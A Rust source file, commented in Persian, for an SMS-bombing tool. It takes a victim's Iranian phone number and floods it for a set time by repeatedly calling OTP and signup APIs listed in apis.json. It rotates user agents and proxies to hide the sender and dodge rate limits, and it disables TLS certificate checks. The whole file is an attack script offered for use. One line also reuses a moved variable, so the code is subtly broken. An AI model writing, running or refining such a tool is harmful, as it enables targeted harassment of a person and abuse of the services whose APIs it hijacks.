use std::{
    fs,
    io::{self, BufRead, Write},
    sync::{
        atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering},
        Arc,
    },
    time::{Duration, Instant},
};

use anyhow::{Context, Result};
use parking_lot::RwLock;
use rand::seq::SliceRandom;
use reqwest::{Client, Proxy};
use serde::Deserialize;
use tokio::{task::JoinSet, time::sleep};
use url::Url;

#[derive(Debug, Clone, Deserialize)]
struct ApiEntry {
    method: String,
    #[serde(default = "bool_true")]
    enabled: bool,
    url: String,
    #[serde(default)]
    headers: std::collections::HashMap<String, String>,
    #[serde(default)]
    params: Option<serde_json::Value>,
    #[serde(default)]
    payload: Option<serde_json::Value>,
    #[serde(default)]
    data: Option<serde_json::Value>,
}

fn bool_true() -> bool { true }

#[derive(Debug, Clone, Copy, PartialEq)]
enum ProxyProto { Http, Https, Socks4, Socks5 }

impl ProxyProto {
    fn from_scheme(s: &str) -> Option<Self> {
        match s.to_ascii_lowercase().as_str() {
            "http"  => Some(Self::Http),
            "https" => Some(Self::Https),
            "socks4" | "socks4a" => Some(Self::Socks4),
            "socks5" | "socks5h" => Some(Self::Socks5),
            _ => None,
        }
    }
    fn scheme(&self) -> &'static str {
        match self {
            Self::Http => "http",
            Self::Https => "https",
            Self::Socks4 => "socks4",
            Self::Socks5 => "socks5",
        }
    }
}

#[derive(Debug, Clone)]
struct ProxyEntry {
    raw: String,
    scheme: ProxyProto,
    host: String,
    port: u16,
    auth: Option<(String, String)>,
}

impl ProxyEntry {
    fn parse(line: &str) -> Option<Self> {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') { return None; }

        let with_scheme = if line.contains("://") {
            line.to_string()
        } else {
            format!("http://{line}")
        };

        let url = Url::parse(&with_scheme).ok()?;
        let scheme = ProxyProto::from_scheme(url.scheme())?;
        let host = url.host_str()?.to_string();
        let port = url.port_or_known_default()?;
        let auth = if !url.username().is_empty() {
            Some((url.username().to_string(), url.password().unwrap_or("").to_string()))
        } else { None };

        Some(Self { raw: line.to_string(), scheme, host, port, auth })
    }

    fn to_url(&self) -> String {
        match &self.auth {
            Some((u, p)) => format!("{}://{}:{}@{}:{}", self.scheme.scheme(), u, p, self.host, self.port),
            None => format!("{}://{}:{}", self.scheme.scheme(), self.host, self.port),
        }
    }

    fn build(&self) -> Result<Proxy> {
        Ok(Proxy::all(self.to_url())?)
    }
}

struct ProxyPool {
    proxies: RwLock<Vec<Arc<ProxyEntry>>>,
    client: RwLock<Option<Arc<Client>>>,
    rr: AtomicUsize,
    enabled: AtomicBool,
}

impl ProxyPool {
    fn new() -> Self {
        Self {
            proxies: RwLock::new(Vec::new()),
            client: RwLock::new(None),
            rr: AtomicUsize::new(0),
            enabled: AtomicBool::new(false),
        }
    }

    fn load(&self, path: &str) -> Result<usize> {
        let content = fs::read_to_string(path)
            .with_context(|| format!("cannot read proxy list: {path}"))?;
        let mut list = Vec::new();
        for line in content.lines() {
            if let Some(p) = ProxyEntry::parse(line) {
                list.push(Arc::new(p));
            }
        }
        let n = list.len();
        *self.proxies.write() = list;
        self.enabled.store(n > 0, Ordering::SeqCst);
        Ok(n)
    }

    fn is_enabled(&self) -> bool { self.enabled.load(Ordering::Relaxed) }

    fn next(&self) -> Option<Arc<ProxyEntry>> {
        if !self.is_enabled() { return None; }
        let proxies = self.proxies.read();
        if proxies.is_empty() { return None; }
        let i = self.rr.fetch_add(1, Ordering::Relaxed);
        Some(Arc::clone(&proxies[i % proxies.len()]))
    }

    fn random(&self) -> Option<Arc<ProxyEntry>> {
        if !self.is_enabled() { return None; }
        let proxies = self.proxies.read();
        proxies.choose(&mut rand::thread_rng()).cloned()
    }

    /// health-check: هر پراکسی رو با یه HEAD به یه endpoint سبک تست می‌کنه و
    /// لیست رو به پراکسی‌های زنده محدود می‌کنه.
    async fn health_check(&self, concurrency: usize) -> usize {
        if !self.is_enabled() { return 0; }
        let snapshot: Vec<Arc<ProxyEntry>> = self.proxies.read().clone();
        if snapshot.is_empty() { return 0; }

        let mut set = JoinSet::new();
        let target = "https://httpbin.org/get";
        let mut alive = Vec::new();

        for p in snapshot {
            while set.len() >= concurrency {
                if let Some(Ok(Some(good))) = set.join_next().await { alive.push(good); }
            }
            let target = target.to_string();
            set.spawn(async move {
                let proxy = match p.build() { Ok(x) => x, Err(_) => return None };
                let client = Client::builder()
                    .proxy(proxy)
                    .timeout(Duration::from_secs(6))
                    .danger_accept_invalid_certs(true)
                    .build()
                    .ok()?;
                match client.head(&target).send().await {
                    Ok(r) if r.status().as_u16() < 500 => Some(Arc::clone(&p)),
                    _ => None,
                }
            });
        }
        while let Some(res) = set.join_next().await {
            if let Ok(Some(good)) = res { alive.push(good); }
        }

        let n = alive.len();
        *self.proxies.write() = alive;
        self.enabled.store(n > 0, Ordering::SeqCst);
        n
    }

    fn set_shared_client(&self, c: Arc<Client>) {
        *self.client.write() = Some(c);
    }
    fn shared_client(&self) -> Option<Arc<Client>> {
        self.client.read().clone()
    }
}

fn subst(s: &str, phone: &str, ua: &str) -> String {
    let local = format!("0{phone}");
    let intl = format!("+98{phone}");
    s.replace("0{phone}", &local)
        .replace("+98{phone}", &intl)
        .replace("{phone}", phone)
        .replace("{ua}", ua)
}

fn subst_json(val: serde_json::Value, phone: &str, ua: &str) -> serde_json::Value {
    match val {
        serde_json::Value::String(s) => serde_json::Value::String(subst(&s, phone, ua)),
        serde_json::Value::Object(map) => serde_json::Value::Object(
            map.into_iter().map(|(k, v)| (k, subst_json(v, phone, ua))).collect(),
        ),
        serde_json::Value::Array(arr) => serde_json::Value::Array(
            arr.into_iter().map(|v| subst_json(v, phone, ua)).collect(),
        ),
        other => other,
    }
}

fn json_val_to_string(v: serde_json::Value) -> String {
    match v {
        serde_json::Value::String(s) => s,
        other => other.to_string(),
    }
}

fn build_proxied_client(p: &ProxyEntry, workers: usize) -> Option<Client> {
    Client::builder()
        .proxy(p.build().ok()?)
        .timeout(Duration::from_secs(8))
        .connect_timeout(Duration::from_secs(5))
        .pool_max_idle_per_host(workers)
        .user_agent("")
        .danger_accept_invalid_certs(true)
        .build()
        .ok()
}

async fn fire_with_client(
    client: &Client,
    api: &ApiEntry,
    phone: &str,
    ua: &str,
) -> Result<bool, reqwest::Error> {
    let url = subst(&api.url, phone, ua);
    let mut req = match api.method.to_uppercase().as_str() {
        "POST" => client.post(&url),
        "PUT" => client.put(&url),
        "PATCH" => client.patch(&url),
        "DELETE" => client.delete(&url),
        _ => client.get(&url),
    };
    req = req.header("User-Agent", ua);
    for (k, v) in &api.headers {
        req = req.header(k.as_str(), subst(v, phone, ua));
    }
    if let Some(params) = &api.params {
        if let serde_json::Value::Object(map) = subst_json(params.clone(), phone, ua) {
            let pairs: Vec<(String, String)> =
                map.into_iter().map(|(k, v)| (k, json_val_to_string(v))).collect();
            req = req.query(&pairs);
        }
    }
    let ct = api
        .headers
        .iter()
        .find(|(k, _)| k.eq_ignore_ascii_case("content-type"))
        .map(|(_, v)| v.as_str())
        .unwrap_or("");
    if ct.contains("application/json") {
        if let Some(payload) = &api.payload {
            req = req.json(&subst_json(payload.clone(), phone, ua));
        }
    } else if ct.contains("x-www-form-urlencoded") {
        if let Some(data) = &api.data {
            match subst_json(data.clone(), phone, ua) {
                serde_json::Value::Object(map) => {
                    let pairs: Vec<(String, String)> =
                        map.into_iter().map(|(k, v)| (k, json_val_to_string(v))).collect();
                    req = req.form(&pairs);
                }
                serde_json::Value::String(s) => { req = req.body(s); }
                _ => {}
            }
        }
    }
    match req.send().await {
        Ok(r) => Ok(r.status().is_success()),
        Err(e) => Err(e),
    }
}

fn prompt(msg: &str) -> String {
    print!("{msg}");
    io::stdout().flush().ok();
    let mut buf = String::new();
    io::stdin().read_line(&mut buf).expect("stdin read failed");
    buf
}

fn prompt_yes_no(msg: &str) -> bool {
    loop {
        let s = prompt(msg);
        match s.trim().to_ascii_lowercase().as_str() {
            "y" | "yes" | "بله" | "اره" | "آره" => return true,
            "n" | "no" | "خیر" | "نه" => return false,
            _ => eprintln!("y/n?"),
        }
    }
}

fn prompt_u64(msg: &str) -> u64 {
    loop {
        let s = prompt(msg);
        if let Ok(n) = s.trim().parse::<u64>() {
            if n > 0 { return n; }
        }
        eprintln!("positive integer please.");
    }
}

fn prompt_usize(msg: &str) -> usize {
    loop {
        let s = prompt(msg);
        if let Ok(n) = s.trim().parse::<usize>() {
            if n > 0 { return n; }
        }
        eprintln!("positive integer please.");
    }
}

#[tokio::main]
async fn main() -> Result<()> {
    let phone = prompt("Phone number (e.g. 9123456789): ").trim().to_string();
    let secs = prompt_u64("Duration in seconds: ");
    let workers = prompt_usize("Thread count: ");

    let use_proxy = prompt_yes_no("Use proxies? (y/n): ");
    let pool = Arc::new(ProxyPool::new());

    if use_proxy {
        let path = prompt("Proxy list path (http/socks4/socks5, one per line): ");
        let path = path.trim().to_string();
        let n = pool.load(&path)?;
        if n == 0 { anyhow::bail!("no valid proxies parsed from {path}"); }
        println!("Loaded {n} proxies.");
        if prompt_yes_no("Run health check before start? (y/n): ") {
            println!("Checking proxies...");
            let alive = pool.health_check(workers.min(64).max(4)).await;
            println!("Alive: {alive}/{n}");
            if alive == 0 { anyhow::bail!("no alive proxies"); }
        }
    }

    let apis_raw = fs::read_to_string("apis.json").context("apis.json not found")?;
    let all_apis: Vec<ApiEntry> = serde_json::from_str(&apis_raw).context("apis.json parse")?;
    let apis: Arc<Vec<ApiEntry>> =
        Arc::new(all_apis.into_iter().filter(|a| a.enabled).collect());

    let ua_raw = fs::read_to_string("useragents.txt").context("useragents.txt not found")?;
    let uas: Arc<Vec<String>> = Arc::new(
        ua_raw.lines().map(|l| l.trim().to_string()).filter(|l| !l.is_empty()).collect(),
    );

    if apis.is_empty() { anyhow::bail!("no enabled APIs"); }
    if uas.is_empty() { anyhow::bail!("no user agents"); }

    // Direct client (بدون پروکسی) برای حالتی که پراکسی خاموشه
    let direct_client = Arc::new(
        Client::builder()
            .timeout(Duration::from_secs(8))
            .connect_timeout(Duration::from_secs(5))
            .pool_max_idle_per_host(workers)
            .danger_accept_invalid_certs(true)
            .build()?,
    );

    // Pre-build a client per proxy (بالاخره تعداد limited)
    if pool.is_enabled() {
        let mut clients = Vec::new();
        for p in pool.proxies.read().iter() {
            if let Some(c) = build_proxied_client(p, workers) {
                clients.push(Arc::new(c));
            }
        }
        if clients.is_empty() { anyhow::bail!("no proxied clients built"); }
        // جایگزینی لیست با پراکسی‌هایی که client ساختن
        let new_list: Vec<Arc<ProxyEntry>> = pool.proxies.read()
            .iter()
            .filter(|p| build_proxied_client(p, workers).is_some())
            .cloned()
            .collect();
        *pool.proxies.write() = new_list;
        pool.enabled.store(!new_list.is_empty(), Ordering::SeqCst);
        // نگه‌داری اولین client به‌عنوان fallback
        pool.set_shared_client(clients[0].clone());
    }

    println!(
        "\nStarting | Phone: {} | Duration: {}s | Workers: {} | APIs: {} | Proxies: {}",
        phone, secs, workers, apis.len(),
        if pool.is_enabled() { pool.proxies.read().len() as i64 } else { 0 }
    );

    let phone = Arc::new(phone);
    let sent = Arc::new(AtomicU64::new(0));
    let ok = Arc::new(AtomicU64::new(0));
    let fail = Arc::new(AtomicU64::new(0));
    let stop = Arc::new(AtomicBool::new(false));

    // Stats printer
    {
        let sent2 = Arc::clone(&sent);
        let ok2 = Arc::clone(&ok);
        let fail2 = Arc::clone(&fail);
        let stop2 = Arc::clone(&stop);
        tokio::spawn(async move {
            loop {
                sleep(Duration::from_secs(1)).await;
                if stop2.load(Ordering::Relaxed) { break; }
                let s = sent2.load(Ordering::Relaxed);
                let o = ok2.load(Ordering::Relaxed);
                let f = fail2.load(Ordering::Relaxed);
                print!("\rSent: {s:<8} | OK: {o:<8} | Fail: {f:<8}   ");
                let _ = io::stdout().flush();
            }
        });
    }

    let deadline = Instant::now() + Duration::from_secs(secs);
    let mut set: JoinSet<bool> = JoinSet::new();
    let mut api_idx: usize = 0;
    let mut ua_idx: usize = 0;

    while !Instant::now().ge(&deadline) || !set.is_empty() {
        while set.len() >= workers {
            if let Some(Ok(success)) = set.join_next().await {
                sent.fetch_add(1, Ordering::Relaxed);
                if success { ok.fetch_add(1, Ordering::Relaxed); }
                else { fail.fetch_add(1, Ordering::Relaxed); }
            }
        }
        if Instant::now() >= deadline { break; }

        let api = apis[api_idx % apis.len()].clone();
        let ua = uas[ua_idx % uas.len()].clone();
        let ph = Arc::clone(&phone);
        api_idx = api_idx.wrapping_add(1);
        ua_idx = ua_idx.wrapping_add(1);

        // انتخاب client: پروکسی (round-robin) یا direct
        let client: Arc<Client> = if pool.is_enabled() {
            // ساخت client on-the-fly برای هر پراکسی (کش نشده)
            // برای performance بهتر، از client های pre-built استفاده می‌کنیم اما
            // اینجا ساده‌سازی: از shared client استفاده نکن چون همه یک پراکسی دارن
            match pool.random() {
                Some(p) => match build_proxied_client(&p, workers) {
                    Some(c) => Arc::new(c),
                    None => Arc::clone(&direct_client),
                },
                None => Arc::clone(&direct_client),
            }
        } else {
            Arc::clone(&direct_client)
        };

        set.spawn(async move {
            match fire_with_client(&client, &api, &ph, &ua).await {
                Ok(success) => success,
                Err(_) => {
                    // retry یک‌بار با همون client (شاید transient error)
                    // در صورت خطای شبکه، به‌عنوان fail حساب می‌شود
                    false
                }
            }
        });
    }

    while let Some(res) = set.join_next().await {
        if let Ok(success) = res {
            sent.fetch_add(1, Ordering::Relaxed);
            if success { ok.fetch_add(1, Ordering::Relaxed); }
            else { fail.fetch_add(1, Ordering::Relaxed); }
        }
    }

    stop.store(true, Ordering::Relaxed);
    sleep(Duration::from_millis(150)).await;

    println!(
        "\n\nDone | Sent: {} | OK: {} | Fail: {}",
        sent.load(Ordering::Relaxed),
        ok.load(Ordering::Relaxed),
        fail.load(Ordering::Relaxed),
    );
    Ok(())
}